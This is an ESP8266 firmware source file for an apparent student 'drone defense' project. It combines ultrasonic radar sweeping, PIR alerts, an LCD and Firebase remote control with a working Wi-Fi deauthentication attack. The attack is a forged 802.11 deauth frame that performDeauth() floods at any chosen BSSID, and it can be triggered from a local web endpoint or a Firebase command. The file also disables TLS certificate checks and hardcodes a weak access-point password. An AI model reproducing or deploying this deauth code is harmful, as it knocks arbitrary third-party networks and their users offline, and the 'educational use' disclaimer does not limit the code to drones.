/*
 * ============================================================================
 * DRONE DETECTION & DEFENSE SYSTEM - ESP8266 FIRMWARE WITH FIREBASE
 * ============================================================================
 * Author: Kareem-3del
 * Engineering College Project
 *
 * This version includes Firebase Realtime Database support for:
 * - Remote monitoring from anywhere
 * - Cloud-based control
 * - Real-time data sync
 *
 * Hardware:
 * - NodeMCU ESP8266
 * - HC-SR04 Ultrasonic Sensor
 * - PIR Motion Sensor
 * - MG996R Servo Motor
 * - I2C LCD 16x2/20x4
 *
 * LEGAL: Educational use only in authorized environments
 * ============================================================================
 */

#include <ESP8266WiFi.h>
#include <ESP8266WebServer.h>
#include <ESP8266HTTPClient.h>
#include <WiFiClientSecureBearSSL.h>
#include <Servo.h>
#include <Wire.h>
#include <LiquidCrystal_I2C.h>
#include <ArduinoJson.h>

// ============================================================================
// FIREBASE CONFIGURATION - UPDATE THESE!
// ============================================================================
#define FIREBASE_HOST "your-project-id.firebaseio.com"  // Without https://
#define FIREBASE_AUTH "your-database-secret"             // Database secret or Auth token

// WiFi Configuration - For Internet Access (Firebase)
#define WIFI_SSID "your-wifi-ssid"          // Your home/lab WiFi
#define WIFI_PASSWORD "your-wifi-password"  // WiFi password

// Also create AP for local laptop connection
#define AP_SSID "DroneDefense_AP"
#define AP_PASS "defense123"

// ============================================================================
// PIN DEFINITIONS
// ============================================================================
#define SERVO_PIN       D4      // GPIO2 - Servo control
#define TRIG_PIN        D5      // GPIO14 - Ultrasonic trigger
#define ECHO_PIN        D6      // GPIO12 - Ultrasonic echo
#define PIR_PIN         D7      // GPIO13 - PIR sensor
#define BUZZER_PIN      D8      // GPIO15 - Buzzer (optional)
#define LED_ALERT_PIN   D0      // GPIO16 - Alert LED

// I2C LCD (SDA = D2/GPIO4, SCL = D1/GPIO5)
#define LCD_ADDRESS     0x27
#define LCD_COLS        16
#define LCD_ROWS        2

// ============================================================================
// CONFIGURATION
// ============================================================================
#define RADAR_MIN_ANGLE     0
#define RADAR_MAX_ANGLE     180
#define RADAR_STEP          2
#define RADAR_DELAY         30
#define MAX_DISTANCE        400
#define DETECTION_THRESHOLD 100

#define FIREBASE_UPDATE_INTERVAL 200   // ms between Firebase updates
#define FIREBASE_COMMAND_CHECK   1000  // ms between command checks

#define DEAUTH_FRAME_COUNT  100
#define DEAUTH_DELAY        1

// ============================================================================
// GLOBAL OBJECTS
// ============================================================================
ESP8266WebServer server(80);
Servo radarServo;
LiquidCrystal_I2C lcd(LCD_ADDRESS, LCD_COLS, LCD_ROWS);
WiFiClientSecure secureClient;

// ============================================================================
// STATE VARIABLES
// ============================================================================
struct RadarData {
    int angle;
    int distance;
    unsigned long timestamp;
};

struct DetectedObject {
    int angle;
    int distance;
    int width;
    bool isMoving;
    unsigned long lastSeen;
};

struct WiFiNetwork {
    String ssid;
    String bssid;
    int channel;
    int rssi;
    bool isDrone;
};

// Radar state
int currentAngle = 90;
int sweepDirection = 1;
bool radarEnabled = true;
RadarData radarBuffer[180];

// Detection state
DetectedObject detectedObjects[10];
int objectCount = 0;
bool pirTriggered = false;
unsigned long lastPirTrigger = 0;

// WiFi scanning
WiFiNetwork networks[50];
int networkCount = 0;

// Deauth state
bool deauthEnabled = false;
String targetBSSID = "";
int targetChannel = 1;

// System state
bool systemArmed = true;
int alertLevel = 0;
bool wifiConnected = false;
bool firebaseEnabled = false;

// Timing
unsigned long lastFirebaseUpdate = 0;
unsigned long lastCommandCheck = 0;
unsigned long lastLcdUpdate = 0;
unsigned long startTime = 0;

// Stats
int totalDetections = 0;
int alertsTriggered = 0;

// ============================================================================
// DEAUTH FRAME
// ============================================================================
uint8_t deauthPacket[26] = {
    0xC0, 0x00, 0x00, 0x00,
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x01, 0x00
};

// ============================================================================
// SETUP
// ============================================================================
void setup() {
    Serial.begin(115200);
    Serial.println("\n\n========================================");
    Serial.println("DRONE DEFENSE SYSTEM - FIREBASE EDITION");
    Serial.println("Author: Kareem-3del");
    Serial.println("========================================\n");

    startTime = millis();

    // Initialize pins
    pinMode(TRIG_PIN, OUTPUT);
    pinMode(ECHO_PIN, INPUT);
    pinMode(PIR_PIN, INPUT);
    pinMode(BUZZER_PIN, OUTPUT);
    pinMode(LED_ALERT_PIN, OUTPUT);

    digitalWrite(BUZZER_PIN, LOW);
    digitalWrite(LED_ALERT_PIN, LOW);

    // Initialize LCD
    Wire.begin(D2, D1);
    lcd.init();
    lcd.backlight();
    lcd.clear();
    lcd.setCursor(0, 0);
    lcd.print("Drone Defense");
    lcd.setCursor(0, 1);
    lcd.print("Firebase Init...");

    // Initialize servo
    radarServo.attach(SERVO_PIN);
    radarServo.write(90);
    delay(500);

    // Setup WiFi (both AP and Station mode)
    setupWiFi();

    // Setup Firebase
    setupFirebase();

    // Setup web server
    setupWebServer();

    // Initialize radar buffer
    for (int i = 0; i < 180; i++) {
        radarBuffer[i].angle = i;
        radarBuffer[i].distance = MAX_DISTANCE;
        radarBuffer[i].timestamp = 0;
    }

    // Startup sweep
    startupSweep();

    lcd.clear();
    lcd.setCursor(0, 0);
    lcd.print(wifiConnected ? "Online Mode" : "Offline Mode");
    lcd.setCursor(0, 1);
    lcd.print("Armed: YES");

    Serial.println("System initialized!");
}

// ============================================================================
// MAIN LOOP
// ============================================================================
void loop() {
    server.handleClient();

    // Read PIR sensor
    checkPIR();

    // Radar sweep
    if (radarEnabled) {
        performRadarSweep();
    }

    // Process detections
    processDetections();

    // Handle deauth
    if (deauthEnabled && targetBSSID.length() > 0) {
        performDeauth();
    }

    // Update Firebase
    if (firebaseEnabled && millis() - lastFirebaseUpdate > FIREBASE_UPDATE_INTERVAL) {
        updateFirebase();
        lastFirebaseUpdate = millis();
    }

    // Check Firebase commands
    if (firebaseEnabled && millis() - lastCommandCheck > FIREBASE_COMMAND_CHECK) {
        checkFirebaseCommands();
        lastCommandCheck = millis();
    }

    // Update LCD
    if (millis() - lastLcdUpdate > 500) {
        updateLCD();
        lastLcdUpdate = millis();
    }

    // Handle alerts
    handleAlerts();

    yield();
}

// ============================================================================
// WIFI SETUP (DUAL MODE: AP + STATION)
// ============================================================================
void setupWiFi() {
    Serial.println("Setting up WiFi...");

    // Set dual mode
    WiFi.mode(WIFI_AP_STA);

    // Start Access Point
    WiFi.softAP(AP_SSID, AP_PASS);
    Serial.print("AP Started: ");
    Serial.println(AP_SSID);
    Serial.print("AP IP: ");
    Serial.println(WiFi.softAPIP());

    // Connect to WiFi for Internet (Firebase)
    if (strlen(WIFI_SSID) > 0 && String(WIFI_SSID) != "your-wifi-ssid") {
        Serial.print("Connecting to WiFi: ");
        Serial.println(WIFI_SSID);

        WiFi.begin(WIFI_SSID, WIFI_PASSWORD);

        int attempts = 0;
        while (WiFi.status() != WL_CONNECTED && attempts < 20) {
            delay(500);
            Serial.print(".");
            attempts++;
        }

        if (WiFi.status() == WL_CONNECTED) {
            wifiConnected = true;
            Serial.println("\nWiFi connected!");
            Serial.print("IP: ");
            Serial.println(WiFi.localIP());
        } else {
            Serial.println("\nWiFi connection failed - running in offline mode");
        }
    } else {
        Serial.println("No WiFi configured - running in offline mode");
    }
}

// ============================================================================
// FIREBASE SETUP
// ============================================================================
void setupFirebase() {
    if (!wifiConnected) {
        Serial.println("Firebase disabled - no WiFi");
        return;
    }

    if (String(FIREBASE_HOST) == "your-project-id.firebaseio.com") {
        Serial.println("Firebase not configured - please update FIREBASE_HOST");
        return;
    }

    // Allow insecure connection for testing (use proper certs in production)
    secureClient.setInsecure();

    firebaseEnabled = true;
    Serial.println("Firebase enabled");

    // Initialize Firebase structure
    initFirebaseStructure();
}

void initFirebaseStructure() {
    // Set initial state in Firebase
    String url = "https://" + String(FIREBASE_HOST) + "/drone_defense/system.json?auth=" + String(FIREBASE_AUTH);

    HTTPClient http;
    http.begin(secureClient, url);
    http.addHeader("Content-Type", "application/json");

    StaticJsonDocument<256> doc;
    doc["armed"] = systemArmed;
    doc["radar_enabled"] = radarEnabled;
    doc["deauth_active"] = deauthEnabled;
    doc["esp_connected"] = true;

    String payload;
    serializeJson(doc, payload);

    int httpCode = http.PATCH(payload);
    if (httpCode > 0) {
        Serial.println("Firebase initialized");
    } else {
        Serial.print("Firebase init failed: ");
        Serial.println(http.errorToString(httpCode));
    }
    http.end();
}

// ============================================================================
// FIREBASE UPDATE
// ============================================================================
void updateFirebase() {
    if (!firebaseEnabled) return;

    // Update radar data
    updateFirebaseRadar();

    // Update detections
    updateFirebaseDetections();

    // Update stats
    updateFirebaseStats();
}

void updateFirebaseRadar() {
    String url = "https://" + String(FIREBASE_HOST) + "/drone_defense/radar.json?auth=" + String(FIREBASE_AUTH);

    HTTPClient http;
    http.begin(secureClient, url);
    http.addHeader("Content-Type", "application/json");

    // Build compact radar data
    StaticJsonDocument<4096> doc;
    doc["current_angle"] = currentAngle;

    JsonArray data = doc.createNestedArray("data");
    for (int i = 0; i < 180; i += 2) {  // Send every other point to reduce data
        data.add(radarBuffer[i].distance);
    }

    String payload;
    serializeJson(doc, payload);

    http.PATCH(payload);
    http.end();
}

void updateFirebaseDetections() {
    String url = "https://" + String(FIREBASE_HOST) + "/drone_defense/detections.json?auth=" + String(FIREBASE_AUTH);

    HTTPClient http;
    http.begin(secureClient, url);
    http.addHeader("Content-Type", "application/json");

    StaticJsonDocument<1024> doc;

    JsonArray objects = doc.createNestedArray("objects");
    for (int i = 0; i < objectCount; i++) {
        JsonObject obj = objects.createNestedObject();
        obj["angle"] = detectedObjects[i].angle;
        obj["distance"] = detectedObjects[i].distance;
        obj["moving"] = detectedObjects[i].isMoving;

        String threat = "low";
        if (detectedObjects[i].distance < 30) threat = "critical";
        else if (detectedObjects[i].distance < 60) threat = "high";
        else if (detectedObjects[i].distance < 100) threat = "medium";
        obj["threat"] = threat;
    }

    String payload;
    serializeJson(doc, payload);

    http.PATCH(payload);
    http.end();
}

void updateFirebaseStats() {
    String url = "https://" + String(FIREBASE_HOST) + "/drone_defense/stats.json?auth=" + String(FIREBASE_AUTH);

    HTTPClient http;
    http.begin(secureClient, url);
    http.addHeader("Content-Type", "application/json");

    StaticJsonDocument<256> doc;
    doc["total_detections"] = totalDetections;
    doc["alerts_triggered"] = alertsTriggered;
    doc["uptime"] = (millis() - startTime) / 1000;
    doc["last_update"] = millis() / 1000;
    doc["object_count"] = objectCount;
    doc["alert_level"] = alertLevel;

    String payload;
    serializeJson(doc, payload);

    http.PATCH(payload);
    http.end();
}

// ============================================================================
// FIREBASE COMMAND CHECK
// ============================================================================
void checkFirebaseCommands() {
    if (!firebaseEnabled) return;

    // Check for arm command
    checkArmCommand();

    // Check for scan command
    checkScanCommand();

    // Check for deauth command
    checkDeauthCommand();
}

void checkArmCommand() {
    String url = "https://" + String(FIREBASE_HOST) + "/drone_defense/commands/arm.json?auth=" + String(FIREBASE_AUTH);

    HTTPClient http;
    http.begin(secureClient, url);

    int httpCode = http.GET();
    if (httpCode == 200) {
        String payload = http.getString();
        if (payload != "null" && payload.length() > 2) {
            StaticJsonDocument<128> doc;
            deserializeJson(doc, payload);

            String action = doc["action"].as<String>();
            if (action == "arm") {
                systemArmed = true;
                radarEnabled = true;
                Serial.println("Remote ARM command received");
            } else if (action == "disarm") {
                systemArmed = false;
                deauthEnabled = false;
                Serial.println("Remote DISARM command received");
            }

            // Clear command
            http.end();
            http.begin(secureClient, url);
            http.sendRequest("DELETE");
        }
    }
    http.end();
}

void checkScanCommand() {
    String url = "https://" + String(FIREBASE_HOST) + "/drone_defense/commands/scan.json?auth=" + String(FIREBASE_AUTH);

    HTTPClient http;
    http.begin(secureClient, url);

    int httpCode = http.GET();
    if (httpCode == 200) {
        String payload = http.getString();
        if (payload != "null" && payload.length() > 2) {
            Serial.println("Remote SCAN command received");
            scanWiFiNetworks();
            uploadNetworksToFirebase();

            // Clear command
            http.end();
            http.begin(secureClient, url);
            http.sendRequest("DELETE");
        }
    }
    http.end();
}

void checkDeauthCommand() {
    String url = "https://" + String(FIREBASE_HOST) + "/drone_defense/commands/deauth.json?auth=" + String(FIREBASE_AUTH);

    HTTPClient http;
    http.begin(secureClient, url);

    int httpCode = http.GET();
    if (httpCode == 200) {
        String payload = http.getString();
        if (payload != "null" && payload.length() > 2) {
            StaticJsonDocument<256> doc;
            deserializeJson(doc, payload);

            String action = doc["action"].as<String>();
            if (action == "start") {
                targetBSSID = doc["target"].as<String>();
                targetChannel = doc["channel"].as<int>();
                deauthEnabled = true;
                Serial.println("Remote DEAUTH START command");
            } else if (action == "stop") {
                deauthEnabled = false;
                targetBSSID = "";
                Serial.println("Remote DEAUTH STOP command");
            }

            // Clear command
            http.end();
            http.begin(secureClient, url);
            http.sendRequest("DELETE");
        }
    }
    http.end();
}

void uploadNetworksToFirebase() {
    String url = "https://" + String(FIREBASE_HOST) + "/drone_defense/detections/networks.json?auth=" + String(FIREBASE_AUTH);

    HTTPClient http;
    http.begin(secureClient, url);
    http.addHeader("Content-Type", "application/json");

    StaticJsonDocument<4096> doc;
    JsonArray nets = doc.to<JsonArray>();

    for (int i = 0; i < networkCount && i < 20; i++) {  // Limit to 20 networks
        JsonObject net = nets.createNestedObject();
        net["ssid"] = networks[i].ssid;
        net["bssid"] = networks[i].bssid;
        net["channel"] = networks[i].channel;
        net["rssi"] = networks[i].rssi;
        net["isDrone"] = networks[i].isDrone;
    }

    String payload;
    serializeJson(doc, payload);

    http.PUT(payload);
    http.end();
}

// ============================================================================
// WEB SERVER SETUP (Same as before for local access)
// ============================================================================
void setupWebServer() {
    server.on("/", HTTP_GET, handleRoot);
    server.on("/status", HTTP_GET, handleStatus);
    server.on("/radar", HTTP_GET, handleRadarData);
    server.on("/scan", HTTP_GET, handleWiFiScan);
    server.on("/deauth/start", HTTP_POST, handleDeauthStart);
    server.on("/deauth/stop", HTTP_GET, handleDeauthStop);
    server.on("/arm", HTTP_GET, handleArm);
    server.on("/disarm", HTTP_GET, handleDisarm);

    server.begin();
    Serial.println("HTTP server started");
}

void handleRoot() {
    String html = "<!DOCTYPE html><html><head><title>Drone Defense</title></head>";
    html += "<body><h1>Drone Defense System - Firebase Edition</h1>";
    html += "<p>Status: " + String(systemArmed ? "ARMED" : "DISARMED") + "</p>";
    html += "<p>WiFi: " + String(wifiConnected ? "Connected" : "Offline") + "</p>";
    html += "<p>Firebase: " + String(firebaseEnabled ? "Enabled" : "Disabled") + "</p>";
    html += "<p>Objects: " + String(objectCount) + "</p>";
    html += "</body></html>";
    server.send(200, "text/html", html);
}

void handleStatus() {
    StaticJsonDocument<512> doc;
    doc["armed"] = systemArmed;
    doc["radarEnabled"] = radarEnabled;
    doc["currentAngle"] = currentAngle;
    doc["pirTriggered"] = pirTriggered;
    doc["objectCount"] = objectCount;
    doc["alertLevel"] = alertLevel;
    doc["deauthActive"] = deauthEnabled;
    doc["wifiConnected"] = wifiConnected;
    doc["firebaseEnabled"] = firebaseEnabled;
    doc["uptime"] = (millis() - startTime) / 1000;

    JsonArray objects = doc.createNestedArray("objects");
    for (int i = 0; i < objectCount; i++) {
        JsonObject obj = objects.createNestedObject();
        obj["angle"] = detectedObjects[i].angle;
        obj["distance"] = detectedObjects[i].distance;
        obj["moving"] = detectedObjects[i].isMoving;
    }

    String response;
    serializeJson(doc, response);

    server.sendHeader("Access-Control-Allow-Origin", "*");
    server.send(200, "application/json", response);
}

void handleRadarData() {
    StaticJsonDocument<4096> doc;
    doc["angle"] = currentAngle;
    doc["direction"] = sweepDirection;

    JsonArray data = doc.createNestedArray("data");
    for (int i = 0; i < 180; i++) {
        JsonObject point = data.createNestedObject();
        point["a"] = radarBuffer[i].angle;
        point["d"] = radarBuffer[i].distance;
    }

    String response;
    serializeJson(doc, response);

    server.sendHeader("Access-Control-Allow-Origin", "*");
    server.send(200, "application/json", response);
}

void handleWiFiScan() {
    scanWiFiNetworks();

    if (firebaseEnabled) {
        uploadNetworksToFirebase();
    }

    StaticJsonDocument<4096> doc;
    JsonArray nets = doc.createNestedArray("networks");

    for (int i = 0; i < networkCount; i++) {
        JsonObject net = nets.createNestedObject();
        net["ssid"] = networks[i].ssid;
        net["bssid"] = networks[i].bssid;
        net["channel"] = networks[i].channel;
        net["rssi"] = networks[i].rssi;
        net["isDrone"] = networks[i].isDrone;
    }
    doc["count"] = networkCount;

    String response;
    serializeJson(doc, response);

    server.sendHeader("Access-Control-Allow-Origin", "*");
    server.send(200, "application/json", response);
}

void handleDeauthStart() {
    if (server.hasArg("bssid") && server.hasArg("channel")) {
        targetBSSID = server.arg("bssid");
        targetChannel = server.arg("channel").toInt();
        deauthEnabled = true;
        server.sendHeader("Access-Control-Allow-Origin", "*");
        server.send(200, "application/json", "{\"status\":\"started\"}");
    } else {
        server.send(400, "application/json", "{\"error\":\"Missing parameters\"}");
    }
}

void handleDeauthStop() {
    deauthEnabled = false;
    targetBSSID = "";
    server.sendHeader("Access-Control-Allow-Origin", "*");
    server.send(200, "application/json", "{\"status\":\"stopped\"}");
}

void handleArm() {
    systemArmed = true;
    radarEnabled = true;
    server.sendHeader("Access-Control-Allow-Origin", "*");
    server.send(200, "application/json", "{\"armed\":true}");
}

void handleDisarm() {
    systemArmed = false;
    deauthEnabled = false;
    alertLevel = 0;
    server.sendHeader("Access-Control-Allow-Origin", "*");
    server.send(200, "application/json", "{\"armed\":false}");
}

// ============================================================================
// SENSOR FUNCTIONS (Same as original)
// ============================================================================
int measureDistance() {
    digitalWrite(TRIG_PIN, LOW);
    delayMicroseconds(2);
    digitalWrite(TRIG_PIN, HIGH);
    delayMicroseconds(10);
    digitalWrite(TRIG_PIN, LOW);

    long duration = pulseIn(ECHO_PIN, HIGH, 30000);
    if (duration == 0) return MAX_DISTANCE;

    int distance = duration * 0.034 / 2;
    return constrain(distance, 0, MAX_DISTANCE);
}

void checkPIR() {
    int pirState = digitalRead(PIR_PIN);

    if (pirState == HIGH) {
        if (!pirTriggered) {
            pirTriggered = true;
            lastPirTrigger = millis();
            Serial.println("PIR Motion Detected!");
            if (systemArmed) alertLevel = max(alertLevel, 1);
        }
    } else {
        if (pirTriggered && millis() - lastPirTrigger > 3000) {
            pirTriggered = false;
        }
    }
}

void performRadarSweep() {
    currentAngle += sweepDirection * RADAR_STEP;

    if (currentAngle >= RADAR_MAX_ANGLE) {
        currentAngle = RADAR_MAX_ANGLE;
        sweepDirection = -1;
    } else if (currentAngle <= RADAR_MIN_ANGLE) {
        currentAngle = RADAR_MIN_ANGLE;
        sweepDirection = 1;
    }

    radarServo.write(currentAngle);
    delay(RADAR_DELAY);

    int distance = measureDistance();
    radarBuffer[currentAngle].distance = distance;
    radarBuffer[currentAngle].timestamp = millis();

    if (distance < DETECTION_THRESHOLD && systemArmed) {
        registerDetection(currentAngle, distance);
    }
}

void registerDetection(int angle, int distance) {
    bool found = false;

    for (int i = 0; i < objectCount; i++) {
        if (abs(detectedObjects[i].angle - angle) < 10) {
            detectedObjects[i].distance = distance;
            detectedObjects[i].lastSeen = millis();
            if (abs(detectedObjects[i].distance - distance) > 5) {
                detectedObjects[i].isMoving = true;
            }
            found = true;
            break;
        }
    }

    if (!found && objectCount < 10) {
        detectedObjects[objectCount].angle = angle;
        detectedObjects[objectCount].distance = distance;
        detectedObjects[objectCount].isMoving = pirTriggered;
        detectedObjects[objectCount].lastSeen = millis();
        objectCount++;
        totalDetections++;
        Serial.println("New object at " + String(angle) + "° dist " + String(distance));
    }
}

void processDetections() {
    unsigned long now = millis();

    for (int i = objectCount - 1; i >= 0; i--) {
        if (now - detectedObjects[i].lastSeen > 5000) {
            for (int j = i; j < objectCount - 1; j++) {
                detectedObjects[j] = detectedObjects[j + 1];
            }
            objectCount--;
        }
    }

    if (objectCount > 0 && systemArmed) {
        for (int i = 0; i < objectCount; i++) {
            if (detectedObjects[i].distance < 30) {
                if (alertLevel < 3) alertsTriggered++;
                alertLevel = 3;
            } else if (detectedObjects[i].distance < 60) {
                alertLevel = max(alertLevel, 2);
            } else {
                alertLevel = max(alertLevel, 1);
            }
        }
    } else if (objectCount == 0) {
        alertLevel = 0;
    }
}

void scanWiFiNetworks() {
    Serial.println("Scanning WiFi...");
    networkCount = WiFi.scanNetworks();
    if (networkCount > 50) networkCount = 50;

    for (int i = 0; i < networkCount; i++) {
        networks[i].ssid = WiFi.SSID(i);
        networks[i].bssid = WiFi.BSSIDstr(i);
        networks[i].channel = WiFi.channel(i);
        networks[i].rssi = WiFi.RSSI(i);

        String ssidLower = networks[i].ssid;
        ssidLower.toLowerCase();

        networks[i].isDrone = (
            ssidLower.indexOf("dji") >= 0 ||
            ssidLower.indexOf("drone") >= 0 ||
            ssidLower.indexOf("phantom") >= 0 ||
            ssidLower.indexOf("mavic") >= 0 ||
            ssidLower.indexOf("spark") >= 0 ||
            ssidLower.indexOf("tello") >= 0 ||
            ssidLower.indexOf("parrot") >= 0 ||
            ssidLower.indexOf("fpv") >= 0 ||
            ssidLower.indexOf("uav") >= 0
        );
    }
    Serial.println("Found " + String(networkCount) + " networks");
}

void performDeauth() {
    if (targetBSSID.length() != 17) return;

    uint8_t bssid[6];
    int values[6];

    if (sscanf(targetBSSID.c_str(), "%x:%x:%x:%x:%x:%x",
               &values[0], &values[1], &values[2],
               &values[3], &values[4], &values[5]) == 6) {

        for (int i = 0; i < 6; i++) bssid[i] = (uint8_t)values[i];

        memcpy(&deauthPacket[4], bssid, 6);
        memcpy(&deauthPacket[10], bssid, 6);
        memcpy(&deauthPacket[16], bssid, 6);

        wifi_set_channel(targetChannel);

        for (int i = 0; i < DEAUTH_FRAME_COUNT; i++) {
            deauthPacket[22] = i & 0xFF;
            deauthPacket[23] = (i >> 8) & 0xFF;
            wifi_send_pkt_freedom(deauthPacket, sizeof(deauthPacket), 0);
            delay(DEAUTH_DELAY);
        }
    }
}

void updateLCD() {
    lcd.setCursor(0, 0);

    if (alertLevel >= 2) {
        lcd.print("!! ALERT Lv" + String(alertLevel) + " !!");
    } else {
        lcd.print(systemArmed ? "ARMED  " : "DISARM ");
        lcd.print(wifiConnected ? "ON " : "OFF");
    }

    lcd.setCursor(0, 1);
    lcd.print("A:");
    lcd.print(currentAngle);
    lcd.print(" O:");
    lcd.print(objectCount);
    lcd.print("     ");
}

void handleAlerts() {
    if (!systemArmed) {
        digitalWrite(LED_ALERT_PIN, LOW);
        digitalWrite(BUZZER_PIN, LOW);
        return;
    }

    switch (alertLevel) {
        case 0:
            digitalWrite(LED_ALERT_PIN, LOW);
            digitalWrite(BUZZER_PIN, LOW);
            break;
        case 1:
            digitalWrite(LED_ALERT_PIN, (millis() / 1000) % 2);
            break;
        case 2:
            digitalWrite(LED_ALERT_PIN, (millis() / 250) % 2);
            break;
        case 3:
            digitalWrite(LED_ALERT_PIN, HIGH);
            digitalWrite(BUZZER_PIN, (millis() / 100) % 2);
            break;
    }
}

void startupSweep() {
    Serial.println("Startup sweep...");
    lcd.clear();
    lcd.print("Startup Sweep");

    for (int angle = 0; angle <= 180; angle += 5) {
        radarServo.write(angle);
        delay(20);
    }
    radarServo.write(90);
    delay(200);
}

extern "C" {
    #include "user_interface.h"
    int wifi_send_pkt_freedom(uint8_t *buf, int len, bool sys_seq);
}
